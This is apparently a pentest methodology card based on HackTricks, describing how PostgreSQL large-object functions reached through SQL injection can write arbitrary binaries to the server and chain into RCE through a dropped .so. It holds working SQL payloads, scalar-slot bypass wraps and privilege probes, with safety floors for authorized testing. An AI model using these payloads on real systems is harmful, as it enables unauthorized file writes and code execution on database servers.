# PostgreSQL Large Objects - Binary File Write

`pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/big-binary-files-upload-postgresql.md)

> Abuse PostgreSQL large-object functions (lo_create/lo_from_bytea/lo_put/lo_export) to stage arbitrary binary files chunk-by-chunk and export them to the server filesystem as the postgres OS user, enabling SELECT-only SQLi to drop native modules/config for RCE.

## Fire when you see (fingerprints)
- PostgreSQL backend reachable via SQL injection (especially SELECT-only / scalar-slot sinks)
- Current role has EXECUTE on lo_export(oid,text) and/or superuser, or lo_compat_privileges enabled
- pg_largeobject / pg_largeobject_metadata catalog accessible
- Need to write a file (.so native module, config overwrite) to a server path writable by the postgres OS user


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm you ALREADY hold a working SQL injection into a PostgreSQL backend on an in-scope target asset (www verb-dispatcher, an API origin, or PG-backed GitLab 18.11.x / Metabase on a sibling corporate host) — PG-specific behavior proven via `version()`, `::regrole` casts parsing, or PG error strings · *expect:* a controllable injection point that is demonstrably Postgres · *→* pass: P1 · fail: this is an ESCALATION card, not a discovery card — no confirmed PG SQLi → not present, stop (go hunt the SQLi first).
- [P0.2] proxy on; use ONLY a disposable export path (`/tmp/ig_<token>`); operator fires each write; baseline the injection with a known-good read. Floor: `lo_export` writes a real OS file that a DB rollback cannot undo — never target a config/binary/extension path on prod in confirmation; disposable path only.

**P1 · Surface mapping**
- [P1.1] classify the sink shape per injectable param: SELECT-only / scalar / `CASE` / `ORDER BY` slot (forces the scalar-slot or `pg_typeof()` wrap) vs full-statement — one line per distinct param.
- [P1.2] identify target classes: the disposable `/tmp` file (benign write proof) vs the real escalation path (postgres module `.so` dir, server config) — note the latter but do NOT touch it on prod.

**P2 · Detection probes**
- [P2.1] *do:* pre-flight privilege check (see Detection/Payloads): `SELECT current_user, rolsuper, has_function_privilege(current_user,'pg_catalog.lo_export(oid,text)','EXECUTE')` · *expect:* `can_call_lo_export = t` (or `rolsuper=t`, or `lo_compat_privileges` on) · *→* pass: P2.2 · fail: role can't export → blocked-by-control, record and stop.
- [P2.2] *do:* confirm SQL-function form not psql meta-command — the sink evaluates `SELECT lo_export(...)` server-side (not `\lo_export` libpq) · *expect:* function resolves server-side · *→* pass: P2.3 · fail: only client-side libpq → no server-write primitive, stop.
- [P2.3] *do:* check `current_setting('transaction_read_only')` + LO ACL via `pg_largeobject_metadata` · *expect:* read-write txn and a creatable/owned LOID · *→* pass: P3 · fail: read-only replica → writes roll back, note and stop.

**P3 · Confirmation**
- [P3.1] *do:* stage a tiny benign LO and export to a disposable path — `lo_from_bytea`/`lo_put` a short unique token into OID 173454, `lo_export(173454,'/tmp/ig_<token>')` (scalar-slot wrap if the sink needs it — see Payloads) · *expect:* file exists server-side; read it back via `lo_import`+`lo_get` (or a second-order/OOB read) showing the token · *→* pass: server-side write primitive confirmed, P4. Floor: disposable path, token-only content, `lo_unlink` after.

**P4 · Exploitation ladder**
- [P4.1] *do:* prove chunked-binary integrity — upload a small multi-page (>2KB) benign binary via `lo_put` byte-offsets (or paged INSERT, exactly one LOBLKSIZE/page except the last), export, compare `md5(lo_get(173454))` to source · *expect:* md5 match (no zero-filled gaps) · *→* pass: arbitrary binary write proven, P4.2. Floor: `lo_unlink`+recreate before any re-upload (lo_put overwrites but does not shrink → stale tail).
- [P4.2] *do:* demonstrate the write LANDS where RCE would chain — place the benign token file into the postgres-writable module/lib dir (confirm writability only; unique benign filename) · *expect:* file present in that dir · *→* pass: file-write-to-exec-dir proven. Floor: benign token file ONLY — do NOT drop a real `.so`, do NOT `CREATE FUNCTION` against it, do NOT overwrite existing config on prod; stop at "I can place a file here."

**P5 · Escalation & chaining**
- [P5.1] escalation ceiling = arbitrary file-write as the postgres OS user. Name the RCE chain — Related `rce-with-postgresql-extensions.md` (write `.so` → `CREATE FUNCTION`) — pivot = postgres can write its module dir AND you can load it. Hold the RCE rung for explicit operator approval (it moves toward code-exec on prod); file-write is the demonstrated ceiling without it.
- [P5.2] chain note: SELECT-only SQLi → RCE with no stacked queries (Lexfo/Ambionics Drupal technique, Related) — pivot = the scalar-slot wrap already landing side effects from P3.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: pre-flight privilege output; baseline vs injected request; the staged-LO debug (`encode(data,'escape')` / `md5(lo_get())`); the exported disposable file + readback showing the token; the `lo_unlink`/cleanup. Raw req/resp + screenshot/HAR, video PoC. Run the 8-gate; severity = demonstrated ceiling (file-write-as-postgres, or RCE only if the extension rung was actually fired under approval) — not imagined RCE.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "role lacks lo_export EXECUTE → blocked-by-control") + evidence ref to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a benign unique-token sentinel staged as a large object, `lo_export`ed to a disposable path, then round-tripped back verbatim — `lo_import('/tmp/ig_<token>')`+`lo_get` (or a second-order/OOB read) shows the token, and `md5(lo_get(loid))` matches the source across a multi-page (>2KB) object = a real server-side write primitive with no zero-filled gaps (consistency across pages = real, not an FP).
- **Success shapes:** pre-flight `can_call_lo_export=t` (or `rolsuper=t`, or `lo_compat_privileges` on); server-side SQL `lo_export` (not libpq `\lo_export`); read-write txn; scalar-slot `(SELECT 1 FROM (SELECT lo_put(...)) _)` or `pg_typeof(lo_put(...))` wrap for CASE/ORDER BY sinks; md5 match across ≥2 pages; the sentinel file also landing in a postgres-writable module/lib dir.
- **Benign proof (floor):** disposable path `/tmp/ig_<token>`, token-only content, `lo_unlink` after; for the exec-dir rung place ONE benign token file only — never a real `.so`, never `CREATE FUNCTION`, never overwrite prod config. "I can place a file here" is the stopping point.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — arbitrary file-write as the postgres OS user (the demonstrated ceiling); Critical only if the extension rung (`.so`→`CREATE FUNCTION`) is actually fired under explicit operator approval. Precondition = an already-confirmed PostgreSQL SQLi reaching `lo_export` (this is an escalation card), recorded separately.
- **Fallback:** clean deterministic oracle (sentinel-file round-trip + md5).

**Dedup:** per-input · key = the SQLi injection point (host + route-template + param) that reaches the `lo_export` primitive (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Pre-flight: SELECT current_user, rolsuper, transaction_read_only, has_function_privilege(current_user,'pg_catalog.lo_export(oid,text)','EXECUTE')
- Check large-object ownership/ACL: SELECT oid, lomowner::regrole, lomacl FROM pg_largeobject_metadata WHERE oid=173454
- Confirm SQL form (SELECT lo_export) not psql meta-command (\lo_export) - only the SQL function writes server-side files
- Debug stored bytes: SELECT loid,pageno,encode(data,'escape') FROM pg_largeobject; SELECT md5(lo_get(loid))


## Exploitation
- Create LOID (lo_create(173454) for fixed OID in blind SQLi; lo_creat(-1) for auto)
- Insert data chunks: direct INSERT/UPDATE into pg_largeobject with decode(base64/hex) one LOBLKSIZE (2048B) page each except last; OR lo_from_bytea/lo_put which auto-split into pages
- lo_import('/path',173454) to clone an existing server file into an LO, patch it, re-export
- Export to filesystem: SELECT lo_export(173454,'/tmp/payload.so'); then lo_unlink to clean up
- Scalar/CASE/ORDER BY sinks: wrap side effect in nested subquery or pg_typeof() since lo_put returns void


## Escalation
- Server-side arbitrary file write as postgres OS user -> chain with RCE via PostgreSQL extensions (write .so then CREATE FUNCTION) or overwrite server config files
- Sparse patching: lo_put at a specific byte offset to tweak only a PE/ELF header or config line before export
- SELECT-only SQLi -> RCE without stacked queries (Lexfo/Ambionics Drupal PG SQLi technique)


## Bypasses
- No stacked queries required - lo_* usable inside a single SELECT expression / scalar slot
- Scalar-slot wrap: (SELECT 1 FROM (SELECT lo_put(173454,0,decode('<HEX>','hex'))) AS _)
- pg_typeof(lo_put(...)) to satisfy type-restrictive CASE/ORDER BY sinks
- lo_compat_privileges enabled disables post-9.0 LO privilege checks, re-opening legacy read/write on misconfigured targets
- Rooted/arbitrary export path limited only by postgres OS-user write permissions


## Payloads
```
SELECT lo_create(173454); INSERT INTO pg_largeobject(loid,pageno,data) VALUES(173454,0,decode('<B64>','base64'));
SELECT lo_from_bytea(173454, decode('<FULL_FILE_HEX>','hex')); SELECT lo_export(173454,'/tmp/payload.so');
SELECT lo_put(173454,2048,decode('<HEX>','hex'));  -- byte offset, not pageno
SELECT lo_import('/path/to/file',173454);
(SELECT 1 FROM (SELECT lo_put(173454,0,decode('<HEX>','hex'))) AS _)  -- scalar-slot wrap
```


## Tools
- split -b 2048 (chunk file)
- base64 -w 0 / xxd -ps -c 99999999999 (encode chunk)


## Notes
- SQL lo_import/lo_export act on the DATABASE SERVER filesystem as postgres OS user; psql \lo_import/\lo_export act on the CLIENT via libpq - only SQL form gives the server write primitive
- Page size LOBLKSIZE = BLCKSZ/4 (normally 2048B); every pageno chunk must be exactly one page except the last or exported file gets zero-filled gaps; hex doubles size (4KB/chunk), base64 = ceil(n/3)*4
- LO catalog changes are transactional - lo_create/lo_put vanish on rollback (make staging exprs return valid values; split over successful requests); lo_export writes a real OS file that rollback cannot restore - test against disposable path
- lo_put overwrites but does NOT shrink - stale tail remains if earlier payload longer; lo_unlink+recreate before fresh upload
- Since PG 9.0 large objects have owner+ACL: SELECT=read, UPDATE=write/truncate, unlink needs ownership/superuser; function EXECUTE and object rights are separate checks


## Related
- pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md
- PostgreSQL SQLi SELECT-only to RCE (Drupal/Lexfo)
